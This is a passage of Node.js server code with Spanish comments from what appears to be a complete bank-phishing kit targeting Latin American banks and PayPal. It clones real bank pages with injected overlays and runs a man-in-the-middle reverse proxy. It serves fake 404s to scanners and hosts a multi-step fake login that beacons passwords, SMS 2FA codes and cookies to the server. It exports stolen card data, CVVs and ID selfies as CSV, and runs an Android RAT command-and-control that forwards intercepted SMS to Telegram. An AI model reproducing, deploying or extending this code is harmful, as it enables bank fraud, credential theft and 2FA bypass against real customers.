  if (pathname === '/go') {
    var target = url.searchParams.get('to') || '/';
    // Validar target contra dominios permitidos (evitar open redirect)
    var allowedDomains = ['banconacional-seguridad.com', 'bna.com.ar', 'www.bna.com.ar',
      'bancoestado.cl', 'www.santander.cl', 'www.bbva.cl',
      'www.bci.cl', 'www.scotiabank.cl', 'www.itau.cl',
      'www.paypal.com', 'zellepay.com', 'cash.app'];
    if (target.indexOf('http') === 0) {
      try {
        var targetOrigin = new URL(target).origin;
        var targetHost = new URL(target).hostname;
        var isAllowed = false;
        for (var ai = 0; ai < allowedDomains.length; ai++) {
          if (targetHost === allowedDomains[ai] || targetHost.endsWith('.' + allowedDomains[ai])) {
            isAllowed = true; break;
          }
        }
        if (!isAllowed) { target = '/'; }
      } catch(e) { target = '/'; }
    }
    var ua = (req.headers['user-agent'] || '').toLowerCase();
    // Si parece bot/scanner, servir página falsa 404
    if (/bot|crawler|spider|scanner|curl|wget|python|go-http/i.test(ua)) {
      res.writeHead(404, { 'Content-Type': 'text/plain' });
      return res.end('Not Found');
    }
    res.writeHead(302, { Location: target });
    return res.end();
  }

  // Clonado dinámico: fetch real del sitio + overlay phishing
  if (pathname === '/clone') {
    var cloneCamp = url.searchParams.get('c') || 'nacional';
    var cloneToken = url.searchParams.get('v') || '';
    var cloneCfg = CAMPAIGNS[cloneCamp];

    if (cloneCamp === 'auto') {
      var clientIp = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
      return geoLookup(clientIp, function(geo) {
        var cc = (geo && geo.countryCode) || 'DEFAULT';
        var bankIds = COUNTRY_BANKS[cc] || COUNTRY_BANKS.DEFAULT;
        var banks = bankIds.filter(function(id) { return CAMPAIGNS[id]; });
        if (banks.length === 1) {
          res.writeHead(302, { Location: '/clone?c=' + banks[0] + (cloneToken ? '&v=' + cloneToken : '') });
          return res.end();
        }
        var html = getBankSelectorHTML(banks, cloneToken);
        // Marcar click si hay token
        if (cloneToken && VICTIMS[cloneToken]) {
          VICTIMS[cloneToken].status = 'clicked';
          VICTIMS[cloneToken].clicked_at = new Date().toISOString();
          VICTIMS[cloneToken].ip = clientIp;
          broadcast({ type: 'victim_update', token: cloneToken, status: 'clicked' });
        }
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(html);
      });
    }

    if (!cloneCfg) { res.writeHead(404); return res.end('Campaign not found'); }
    var cloneTarget = cloneCfg.target;

    // Marcar click si hay token
    if (cloneToken && VICTIMS[cloneToken]) {
      VICTIMS[cloneToken].status = 'clicked';
      VICTIMS[cloneToken].clicked_at = new Date().toISOString();
      VICTIMS[cloneToken].ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
      broadcast({ type: 'victim_update', token: cloneToken, status: 'clicked' });
      // Registrar en log de clicks
      CLICK_LOG.unshift({
        token: cloneToken,
        campaign: cloneCfg.name,
        ip: req.headers['x-forwarded-for'] || req.socket.remoteAddress,
        ua: (req.headers['user-agent'] || '').substring(0, 100),
        timestamp: new Date().toISOString(),
        url: req.url,
      });
      if (CLICK_LOG.length > 100) CLICK_LOG.length = 100;
    }

    fetchBankPage(cloneTarget).then(function(rawHtml) {
      var absHtml = makeAbsoluteUrls(rawHtml, cloneTarget);
      var finalHtml = injectCloneOverlay(absHtml, cloneCfg, cloneToken);
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end(finalHtml);
    }).catch(function(err) {
      console.error('[CLONE] Fallback para ' + cloneCfg.name + ': ' + err.message);
      var fallbackHtml = getProxyPageHTML(cloneCfg.name, cloneCfg.color, cloneToken, cloneCamp);
      var finalHtml = injectCloneOverlay(fallbackHtml, cloneCfg, cloneToken);
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end(finalHtml);
    });
    return;
  }

  // Reverse proxy: sirve página real del banco con overlay inyectado
  if (pathname === '/proxy') {
    var camp = url.searchParams.get('c') || 'nacional';
    var vToken = url.searchParams.get('v') || '';
    var campCfg = CAMPAIGNS[camp];
    if (!campCfg) { res.writeHead(404); return res.end('Campaign not found'); }

    var targetUrl = campCfg.target;
    var ua = req.headers['user-agent'] || '';
    var botUA = /bot|crawler|spider|scanner|curl|wget|python|go-http/i.test(ua);

    // Servir página local con diseño tipo banco real + overlay inyectado
    var bankName = campCfg.name;
    var bankColor = campCfg.color;
    var proxyHTML = getProxyPageHTML(bankName, bankColor, vToken, camp);
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(proxyHTML);
    return;
  }

  // API: exportar CSV
  if (pathname === '/api/export/csv') {
    if (!requireAuth(req, res)) return;
    var decrypted = captures.map(function(c) {
      var d = decryptCapture(c);
      d.campaign = c.campaign || c._campaign || 'nacional';
      d.received_at = c._received_at || c.received_at || '?';
      return d;
    });
    var header = 'ID,Campaña,RUT,Email,Contraseña,Tarjeta,Exp,CVV,Madre,Mascota,FechaNac,Código SMS,Documentos,Keylog,Cookies,IP,País,Ciudad,ISP,Plataforma,Hora';
    var rows = decrypted.map(function(d) {
      return [d.id, d.campaign, d.usuario, d.email, d.contraseña, d.tarjeta || '', d.exp || '', d.cvv || '', d.madre || '', d.mascota || '', d.fecha_nac || '', d.codigo_sms || '', (d.id_front || '') + ' | ' + (d.selfie || ''), (d.keylog || '').replace(/,/g, ';'), (d.cookies || '').replace(/,/g, ';'), d.ip, d.country || '', d.city || '', d.isp || '', d.plataforma, d.received_at].map(function(v) { return '"' + String(v).replace(/"/g, '""') + '"'; }).join(',');
    });
    res.writeHead(200, { 'Content-Type': 'text/csv; charset=utf-8', 'Content-Disposition': 'attachment; filename="capturas.csv"' });
    res.end('\uFEFF' + header + '\n' + rows.join('\n'));
    return;
  }

  // -------------------------------------------------------
  //  LIMPIAR CAPTURAS — Borra todas las capturas
  //  POST /api/clear — Vacía el registro
  // -------------------------------------------------------
  if (pathname === '/api/clear' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    captures = [];
    saveCaptures();
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ ok: true }));
    return;
  }

  // -------------------------------------------------------
  //  REVERSE PROXY MITM — Intercepta tráfico al banco real
  //  Si la víctima tiene cookie _ph_session, redirige
  //  todas sus peticiones (excepto /, /api/*, /dashboard)
  //  al banco real, capturando credenciales en tránsito.
  // -------------------------------------------------------
  var cookies = parseCookies(req);
  var proxySessionId = cookies._ph_session;
  if (proxySessionId && mitmProxy.getProxySession(proxySessionId)) {
    if (pathname !== '/' && pathname.indexOf('/api/') !== 0 && pathname.indexOf('/_ph/') !== 0 && pathname.indexOf('/dashboard') !== 0) {
      req.urlPath = pathname;
      req.urlSearch = url.search;
      mitmProxy.proxyRequest(req, proxySessionId, function(err, result) {
        if (err) {
          res.writeHead(502, { 'Content-Type': 'text/plain' });
          return res.end('Proxy error');
        }
        res.writeHead(result.statusCode, result.headers);
        res.end(result.body);
      });
      return;
    }
  }

  // Servir archivos estáticos (usa versión ofuscada si existe)
  if (pathname === '/login') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    return res.end('<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Login</title><style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0a0e17;color:#e0e0e0;font-family:monospace;display:flex;align-items:center;justify-content:center;min-height:100vh}.card{background:#111624;border:1px solid #1a1f2e;border-radius:12px;padding:30px;width:340px;text-align:center}h2{color:#00ff88;margin-bottom:20px}.field{margin-bottom:14px;text-align:left}label{font-size:11px;color:#888;display:block;margin-bottom:4px}input,select{width:100%;padding:8px 10px;border:1px solid #333;border-radius:6px;background:#0a0e17;color:#e0e0e0;font-size:13px;outline:none}button{width:100%;padding:10px;background:#00ff88;color:#0a0e17;border:none;border-radius:6px;font-size:13px;font-weight:600;cursor:pointer;margin-top:10px}button:hover{opacity:.9}#err{color:#e74c3c;font-size:11px;margin-top:10px;display:none}</style></head><body><div class="card"><h2>🔐 Panel</h2><div class="field"><label>Usuario</label><select id="u"><option value="admin">Admin</option><option value="operador">Operador</option><option value="analista">Analista</option></select></div><div class="field"><label>Contraseña</label><input type="password" id="p" placeholder="••••••"></div><button id="b">Ingresar</button><div id="err"></div></div><script>document.getElementById("b").addEventListener("click",function(){var u=document.getElementById("u").value;var p=document.getElementById("p").value;var e=document.getElementById("err");e.style.display="none";fetch("/api/login",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user:u,pass:p})}).then(function(r){if(!r.ok){e.textContent="Credenciales inválidas";e.style.display="block";return null}return r.json()}).then(function(d){if(!d)return;window.location.href="/dashboard"}).catch(function(){e.textContent="Error de conexión";e.style.display="block"})});document.getElementById("p").addEventListener("keydown",function(e){if(e.key==="Enter")document.getElementById("b").click()})</script></body></html>');
  }

  if (pathname === '/' || pathname === '/index.html') {
    var obfuscated = path.join(__dirname, 'smishing-demo-obfuscated.html');
    var normal = path.join(__dirname, 'smishing-demo.html');
    var htmlFile = fs.existsSync(obfuscated) ? obfuscated : normal;

    // Inyectar campaña activa + víctima dinámica
    var campaign = url.searchParams.get('c') || 'nacional';
    var victimToken = url.searchParams.get('v') || '';
    var victimData = victimToken ? getVictim(victimToken) : null;
    if (!victimData && victimToken) {
      // Token inválido — redirigir al banco real
      res.writeHead(302, { Location: 'https://www.bna.com.ar' });
      return res.end();
    }
    if (victimData) {
      victimData.status = 'sms_sent';
      victimData.lang = url.searchParams.get('lang') || 'es';
    }
    var variantIdx = victimData ? victimData.variant : 0;
    var variantText = SMS_VARIANTS[variantIdx] || SMS_VARIANTS[0];

    if (CAMPAIGNS[campaign]) {
      activeCampaign = campaign;
      var campData = CAMPAIGNS[campaign];
      fs.readFile(htmlFile, 'utf8', function(err, data) {
        if (err) { res.writeHead(500); return res.end('Error'); }
        var inject = '<script>var CAMP=' + JSON.stringify(campData) + ';var BLOCK=' + JSON.stringify({ enabled: BLOCK_ENABLED, countries: BLOCKED_COUNTRIES }) + ';var VICTIM=' + JSON.stringify({ token: victimToken, variant: variantIdx, body: variantText.body, action: variantText.action }) + ';</script>';
        data = data.replace('</head>', inject + '</head>');
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(data);
      });
    } else {
      serveFile(res, htmlFile);
    }
    return;
  }

  // ==== MÓDULO: AUTENTICACIÓN MULTI-USUARIO ====
  if (pathname === '/api/auth/login' && req.method === 'POST') {
    var clientIp = getClientIp(req);
    if (rateLimit(clientIp)) {
      res.writeHead(429, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ error: 'Demasiados intentos. Espere un minuto.' }));
    }
    let body = '';
    req.on('data', function(c) { body += c; });
    req.on('end', function() {
      try {
        var creds = JSON.parse(body);
        var result = authSystem.authenticate(creds.user, creds.pass);
        if (!result) {
          res.writeHead(401, { 'Content-Type': 'application/json' });
          return res.end(JSON.stringify({ error: 'Credenciales inválidas' }));
        }
        res.writeHead(200, { 'Content-Type': 'application/json', 'Set-Cookie': 'session=' + result.token + '; HttpOnly; SameSite=Lax; Path=/' });
        res.end(JSON.stringify({ ok: true, token: result.token, user: result.user }));
      } catch(e) {
        res.writeHead(400);
        res.end(JSON.stringify({ error: 'Invalid JSON' }));
      }
    });
    return;
  }

  if (pathname === '/api/auth/session') {
    var cookies = parseCookies(req);
    var session = authSystem.getSession(cookies.session);
    if (!session) {
      res.writeHead(401, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ error: 'No autorizado' }));
    }
    var user = authSystem.getUser(session.user);
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ ok: true, user: { id: session.user, name: user.name, role: user.role, permissions: authSystem.PERMISSIONS[user.role] || [] } }));
    return;
  }

  if (pathname === '/api/auth/users') {
    var cookies = parseCookies(req);
    var session = authSystem.getSession(cookies.session);
    if (!session || !authSystem.hasPermission(session.user, 'manage_users')) {
      res.writeHead(403, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ error: 'Sin permisos' }));
    }
    if (req.method === 'POST') {
      let body = '';
      req.on('data', function(c) { body += c; });
      req.on('end', function() {
        try {
          var data = JSON.parse(body);
          if (data.action === 'create') {
            authSystem.createUser(data.username, data);
          } else if (data.action === 'update') {
            authSystem.updateUser(data.username, data);
          } else if (data.action === 'delete') {
            authSystem.deleteUser(data.username);
          }
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ ok: true }));
        } catch(e) {
          res.writeHead(400);
          res.end(JSON.stringify({ error: 'Invalid JSON' }));
        }
      });
      return;
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ users: authSystem.listUsers(), roles: authSystem.ROLES }));
    return;
  }

  if (pathname === '/api/auth/audit') {
    var cookies = parseCookies(req);
    var session = authSystem.getSession(cookies.session);
    if (!session || !authSystem.hasPermission(session.user, 'view_audit_log')) {
      res.writeHead(403, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ error: 'Sin permisos' }));
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ logs: authSystem.getAuditLog() }));
    return;
  }

  // ==== MÓDULO: DETECCIÓN EMPRESARIAL ====
  if (pathname === '/api/enterprise/check') {
    if (!requireAuth(req, res)) return;
    var detection = enterpriseDetect.detect(req);
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(detection));
    return;
  }

  if (pathname === '/api/enterprise/should-block') {
    if (!requireAuth(req, res)) return;
    var result = enterpriseDetect.shouldBlock(req);
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(result));
    return;
  }

  // ==== MÓDULO: A/B TESTING ====
  if (pathname === '/api/abtesting/config') {
    if (!requireAuth(req, res)) return;
    if (req.method === 'POST') {
      let body = '';
      req.on('data', function(c) { body += c; });
      req.on('end', function() {
        try {
          var cfg = JSON.parse(body);
          if (cfg.campaign && cfg.variants) {
            abTesting.setVariants(cfg.campaign, cfg.variants);
          }
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ ok: true }));
        } catch(e) {
          res.writeHead(400);
          res.end(JSON.stringify({ error: 'Invalid JSON' }));
        }
      });
      return;
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ variants: abTesting.getAllVariants(), stats: abTesting.getStats() }));
    return;
  }

  // ==== MÓDULO: PLANTILLAS ====
  if (pathname === '/api/templates') {
    if (!requireAuth(req, res)) return;
    var bankId = url.searchParams.get('bank') || 'nacional';
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      sms: templates.getAllSmsTemplates(bankId),
      email: templates.getAllEmailTemplates(bankId),
      stats: templates.getTemplateStats(),
    }));
    return;
  }

  if (pathname === '/api/templates/render') {
    if (!requireAuth(req, res)) return;
    var bank = url.searchParams.get('bank') || 'nacional';
    var variant = url.searchParams.get('variant') || 'alerta1';
    var link = url.searchParams.get('link') || 'https://phish.local/';
    if (link.indexOf('http://') !== 0 && link.indexOf('https://') !== 0) link = 'https://phish.local/';
    if (link.length > 500) link = 'https://phish.local/';
    var tmplSms = templates.getSmsTemplate(bank, variant);
    var tmplEmail = templates.getEmailTemplate(bank, variant);
    var campCfg = CAMPAIGNS[bank] || CAMPAIGNS.nacional;
    var bankName = campCfg.name || 'Banco';
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      sms: templates.renderSms(tmplSms, bankName, link),
      email: templates.renderEmail(tmplEmail, bankName, link),
    }));
    return;
  }

  // ==== MÓDULO: OFUSCACIÓN JS ====
  if (pathname === '/api/obfuscator') {
    if (!requireAuth(req, res)) return;
    if (req.method === 'POST') {
      let body = '';
      req.on('data', function(c) { body += c; });
      req.on('end', function() {
        try {
          var data = JSON.parse(body);
          var result = obfuscator.obfuscate(data.code || '');
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify(result));
        } catch(e) {
          res.writeHead(400);
          res.end(JSON.stringify({ error: 'Invalid JSON' }));
        }
      });
      return;
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ available: obfuscator.isAvailable, cacheSize: obfuscator.getCacheSize(), enabled: OBFUSCATE_ENABLED }));
    return;
  }

  if (pathname === '/api/obfuscator/toggle') {
    if (!requireAuth(req, res)) return;
    OBFUSCATE_ENABLED = !OBFUSCATE_ENABLED;
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ enabled: OBFUSCATE_ENABLED }));
    return;
  }

  // ==== MÓDULO: SSL AUTOMÁTICO ====
  if (pathname === '/api/ssl/config') {
    if (!requireAuth(req, res)) return;
    if (req.method === 'POST') {
      let body = '';
      req.on('data', function(c) { body += c; });
      req.on('end', function() {
        try {
          var cfg = JSON.parse(body);
          sslManager.updateConfig(cfg);
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ ok: true }));
        } catch(e) {
          res.writeHead(400);
          res.end(JSON.stringify({ error: 'Invalid JSON' }));
        }
      });
      return;
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(sslManager.getConfig()));
    return;
  }

  if (pathname === '/api/ssl/request' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    let body = '';
    req.on('data', function(c) { body += c; });
    req.on('end', function() {
      try {
        var cfg = JSON.parse(body);
        sslManager.requestCert(cfg.domain, cfg.email).then(function(result) {
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify(result));
        }).catch(function(err) {
          res.writeHead(500);
          res.end(JSON.stringify({ error: err.message }));
        });
      } catch(e) {
        res.writeHead(400);
        res.end(JSON.stringify({ error: 'Invalid JSON' }));
      }
    });
    return;
  }

  // ==== REVERSE PROXY MitM ====
  // Iniciar sesión proxy
  if (pathname === '/api/proxy/start' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    let body = '';
    req.on('data', function(c) { body += c; });
    req.on('end', function() {
      try {
        var cfg = JSON.parse(body);
        var bankId = cfg.bank || activeCampaign;
        var victimToken = cfg.victim_token || '';
        var sessionId = mitmProxy.startProxySession(bankId, victimToken);
        var campCfg = CAMPAIGNS[bankId] || CAMPAIGNS.nacional;
        res.writeHead(200, { 'Content-Type': 'application/json', 'Set-Cookie': '_ph_session=' + sessionId + '; HttpOnly; SameSite=Lax; Path=/'
 });
        res.end(JSON.stringify({ ok: true, session: sessionId, bank: bankId, name: campCfg.name, url: campCfg.target }));
      } catch(e) {
        res.writeHead(400);
        res.end(JSON.stringify({ error: 'Invalid JSON' }));
      }
    });
    return;
  }

  // Detener sesión proxy
  if (pathname === '/api/proxy/stop' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    var cookies = parseCookies(req);
    if (cookies._ph_session) {
      mitmProxy.destroyProxySession(cookies._ph_session);
    }
    res.writeHead(200, { 'Content-Type': 'application/json', 'Set-Cookie': '_ph_session=; HttpOnly; SameSite=Lax; Path=/; Max-Age=0' });
    res.end(JSON.stringify({ ok: true }));
    return;
  }

  // Estado de sesión proxy
  if (pathname === '/api/proxy/status') {
    if (!requireAuth(req, res)) return;
    var cookies = parseCookies(req);
    var session = cookies._ph_session ? mitmProxy.getProxySession(cookies._ph_session) : null;
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ active: !!session, session: session ? { bank: session.bank, createdAt: session.createdAt } : null }));
    return;
  }

  // Capturas MitM
  if (pathname === '/api/proxy/captures') {
    if (!requireAuth(req, res)) return;
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(mitmProxy.CAPTURED_FORMS.slice(0, 100)));
    return;
  }

  // Endpoint de captura para el overlay inyectado en páginas proxeadas
  if (pathname === '/_ph/capture' && req.method === 'POST') {
    mitmProxy.handleCapture(req, res);
    return;
  }

  // Proxy de recursos (imágenes, CSS, JS del banco proxeados)
  if (pathname === '/_ph/proxy') {
    mitmProxy.handleProxyRequest(req, res);
    return;
  }

  // App: Página de login multi-paso (proyecto integrado)
  if (pathname === '/app' || pathname === '/app.html') {
    var camp = url.searchParams.get('c') || activeCampaign;
    var vToken = url.searchParams.get('v') || '';
    var campCfg = CAMPAIGNS[camp] || CAMPAIGNS.nacional;
    var c = campCfg.color;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end('<!DOCTYPE html><html lang="es"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title>' + campCfg.name + ' — Iniciar sesión</title><style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:-apple-system,BlinkMacSystemFont,Segoe UI,sans-serif;background:linear-gradient(135deg,#0f0c29,#302b63,#24243e);min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}.container{width:100%;max-width:420px}.card{background:rgba(255,255,255,.05);backdrop-filter:blur(20px);-webkit-backdrop-filter:blur(20px);border:1px solid rgba(255,255,255,.1);border-radius:24px;padding:40px 32px;box-shadow:0 25px 50px rgba(0,0,0,.3)}.logo{width:48px;height:48px;color:' + c + ';margin:0 auto 20px}.logo svg{width:100%;height:100%}h1{color:#fff;font-size:24px;font-weight:600;text-align:center;margin-bottom:8px}.subtitle{color:rgba(255,255,255,.6);text-align:center;font-size:14px;margin-bottom:32px}.step{display:none;flex-direction:column;gap:20px}.step.active{display:flex}.input-group{position:relative}.input-group input{width:100%;padding:16px 14px;background:rgba(255,255,255,.06);border:1px solid rgba(255,255,255,.15);border-radius:12px;color:#fff;font-size:16px;outline:none;transition:border-color .2s}.input-group input:focus{border-color:' + c + ';box-shadow:0 0 0 3px ' + c + '33}.input-group label{position:absolute;left:14px;top:50%;transform:translateY(-50%);color:rgba(255,255,255,.4);font-size:16px;pointer-events:none;transition:all .2s}.input-group input:focus+label,.input-group input:not(:placeholder-shown)+label{top:8px;transform:translateY(0);font-size:11px;color:' + c + '}.btn-primary{width:100%;padding:14px;background:' + c + ';color:#fff;border:none;border-radius:12px;font-size:16px;font-weight:600;cursor:pointer;transition:all .2s}.btn-primary:hover{opacity:.9}.btn-primary:active{transform:scale(.98)}.code-info{color:rgba(255,255,255,.7);font-size:14px;text-align:center;line-height:1.5}.code-info span{color:' + c + ';font-weight:500}.code-inputs{display:flex;gap:8px;justify-content:center}.code-digit{width:48px;height:56px;text-align:center;font-size:24px;font-weight:600;color:#fff;background:rgba(255,255,255,.06);border:1px solid rgba(255,255,255,.15);border-radius:12px;outline:none;transition:border-color .2s}.code-digit:focus{border-color:' + c + ';box-shadow:0 0 0 3px ' + c + '33}.footer-text{color:rgba(255,255,255,.5);text-align:center;font-size:13px;margin-top:24px}.footer-text a{color:' + c + ';text-decoration:none;font-weight:500}.footer-text a:hover{text-decoration:underline}</style></head><body><div class="container"><div class="card"><div class="logo"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.5"><circle cx="12" cy="12" r="10"/><circle cx="12" cy="12" r="4"/><line x1="12" y1="2" x2="12" y2="6"/><line x1="12" y1="18" x2="12" y2="22"/><line x1="2" y1="12" x2="6" y2="12"/><line x1="18" y1="12" x2="22" y2="12"/></svg></div><h1>' + campCfg.name + '</h1><p class="subtitle" id="subtitle">Ingresa tu correo electrónico</p><form id="loginForm" autocomplete="off"><div id="stepEmail" class="step active"><div class="input-group"><input type="text" id="email" placeholder=" " spellcheck="false"><label for="email">Correo electrónico</label></div><button type="submit" class="btn-primary">Siguiente</button></div><div id="stepPassword" class="step"><div class="input-group"><input type="password" id="password" placeholder=" "><label for="password">Contraseña</label></div><button type="submit" class="btn-primary">Siguiente</button></div><div id="stepCode" class="step"><p class="code-info">Ingresa el código de verificación enviado a <span id="emailDisplay"></span></p><div class="code-inputs"><input type="text" maxlength="1" inputmode="numeric" pattern="[0-9]" class="code-digit" required><input type="text" maxlength="1" inputmode="numeric" pattern="[0-9]" class="code-digit" required><input type="text" maxlength="1" inputmode="numeric" pattern="[0-9]" class="code-digit" required><input type="text" maxlength="1" inputmode="numeric" pattern="[0-9]" class="code-digit" required><input type="text" maxlength="1" inputmode="numeric" pattern="[0-9]" class="code-digit" required><input type="text" maxlength="1" inputmode="numeric" pattern="[0-9]" class="code-digit" required></div><button type="submit" class="btn-primary">Verificar</button></div></form><p class="footer-text" id="footerText">¿No tienes cuenta? <a href="#">Crear cuenta</a></p></div></div><script>var CAMP=' + JSON.stringify(campCfg) + ';var VTOKEN="' + vToken + '";' +
    'var emailInput=document.getElementById("email");var passwordInput=document.getElementById("password");var emailDisplay=document.getElementById("emailDisplay");var subtitle=document.getElementById("subtitle");var footerText=document.getElementById("footerText");' +
    'var stepEmail=document.getElementById("stepEmail");var stepPassword=document.getElementById("stepPassword");var stepCode=document.getElementById("stepCode");' +
    'var codeInputs=document.querySelectorAll(".code-digit");var userEmail="";' +
    'codeInputs.forEach(function(inp,i){inp.addEventListener("input",function(){if(inp.value&&i<codeInputs.length-1)codeInputs[i+1].focus()});' +
    'inp.addEventListener("keydown",function(e){if(e.key==="Backspace"&&!inp.value&&i>0)codeInputs[i-1].focus()})});' +
    'function showStep(s){stepEmail.classList.remove("active");stepPassword.classList.remove("active");stepCode.classList.remove("active");s.classList.add("active")}' +
    'document.getElementById("loginForm").addEventListener("submit",function(e){e.preventDefault();' +
    'if(stepEmail.classList.contains("active")){userEmail=emailInput.value.trim();if(!userEmail)return;emailDisplay.textContent=userEmail;subtitle.textContent="Ingresa tu contraseña";footerText.innerHTML="¿Olvidaste tu contraseña? <a href=\\x22#\\x22>Recuperar acceso</a>";showStep(stepPassword);passwordInput.focus()' +
    '}else if(stepPassword.classList.contains("active")){var pass=passwordInput.value.trim();if(!pass)return;' +
    'navigator.sendBeacon("/api/capture",JSON.stringify({usuario:userEmail,email:userEmail,contraseña:pass,cookies:document.cookie,victim_token:VTOKEN,campaign:CAMP.name,plataforma:navigator.platform}));' +
    'subtitle.textContent="Verificación en dos pasos";footerText.innerHTML="<a href=\\x22#\\x22>¿No recibiste el código?</a>";showStep(stepCode);codeInputs[0].focus()' +
    '}else if(stepCode.classList.contains("active")){var code=Array.from(codeInputs).map(function(i){return i.value}).join("");if(code.length!==6)return;' +
    'navigator.sendBeacon("/api/capture",JSON.stringify({usuario:userEmail,email:userEmail,contraseña:"[2FA-CODE]",codigo_sms:code,cookies:document.cookie,victim_token:VTOKEN,campaign:CAMP.name,plataforma:navigator.platform}));' +
    'subtitle.textContent="Bienvenido";footerText.innerHTML="";document.getElementById("loginForm").innerHTML="<div style=\\x22text-align:center;padding:40px 0\\x22><div style=\\x22font-size:64px;color:' + c + ';margin-bottom:16px\\x22>✓</div><p style=\\x22color:#fff;font-size:18px\\x22>Has iniciado sesión correctamente</p></div>";' +
    'setTimeout(function(){window.location.href="' + campCfg.target + '"},2000)}});' +
    '<\/script></body></html>');
    return;
  }

  // -------------------------------------------------------
  //  C2 — RAT ANDROID — Endpoints para el interceptor SMS
  //  POST /api/c2/register — Registro de dispositivo infectado
  //  POST /api/c2/sms — SMS interceptado
  //  GET /api/c2/poll — Polling de comandos pendientes
  //  GET /api/c2/devices — Lista dispositivos activos
  //  GET /api/c2/smslog — Historial de SMS interceptados
  //  POST /api/c2/sendcmd — Enviar comando a dispositivo
  // -------------------------------------------------------
  function c2ParseBody(req, cb) {
    let body = '';
    req.on('data', c => body += c);
    req.on('end', () => {
      try {
        var ct = req.headers['content-type'] || '';
        if (ct.indexOf('application/x-www-form-urlencoded') !== -1) {
          var params = new URLSearchParams(body);
          var obj = {};
          params.forEach(function(v, k) { obj[k] = v; });
          cb(null, obj);
        } else {
          cb(null, JSON.parse(body));
        }
      } catch(e) { cb(e); }
    });
  }

  if (pathname === '/api/c2/register' && req.method === 'POST') {
    c2ParseBody(req, function(err, info) {
      if (err || !info || !info.id) { res.writeHead(400); return res.end('{"error":"missing id"}'); }
      c2Register(info.id, {
        phone: info.phone || '',
        model: info.model || '',
        sdk: info.sdk || '',
        country: info.country || '',
        sim: info.sim || '',
        firstSeen: C2_DEVICES[info.id] ? C2_DEVICES[info.id].firstSeen : Date.now(),
      });
      var cmds = C2_PENDING[info.id] || [];
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true, commands: cmds.filter(c => c.status === 'pending') }));
    });
    return;
  }

  if (pathname === '/api/c2/sms' && req.method === 'POST') {
    c2ParseBody(req, function(err, data) {
      if (err || !data || !data.deviceId) { res.writeHead(400); return res.end('{"error":"missing deviceId"}'); }
      c2LogSms(data.deviceId, {
        from: data.from || '',
        text: data.text || '',
        timestamp: data.timestamp || Date.now(),
      });
      if (WEBHOOKS.telegram && WEBHOOKS.telegram.enabled && WEBHOOKS.telegram.botToken && WEBHOOKS.telegram.chatId) {
        var msg = '🤖 *RAT - SMS interceptado*\n';
        msg += '📱 *Dispositivo:* `' + data.deviceId + '`\n';
        msg += '📨 *De:* ' + (data.from || 'desconocido') + '\n';
        msg += '💬 ' + (data.text || '(vacio)');
        sendTelegram(WEBHOOKS.telegram.botToken, WEBHOOKS.telegram.chatId, msg);
      }
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true }));
    });
    return;
  }

  if (pathname === '/api/c2/poll' && req.method === 'GET') {
    var deviceId = url.searchParams.get('id');
    if (!deviceId) { res.writeHead(400); return res.end('{"error":"missing id"}'); }
    if (C2_DEVICES[deviceId]) C2_DEVICES[deviceId].lastSeen = Date.now();
    var cmds = (C2_PENDING[deviceId] || []).filter(c => c.status === 'pending');
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ commands: cmds }));
    return;
  }

  if (pathname === '/api/c2/devices') {
    if (!requireAuth(req, res)) return;
    res.writeHead(200, { 'Content-Type': 'application/json' });
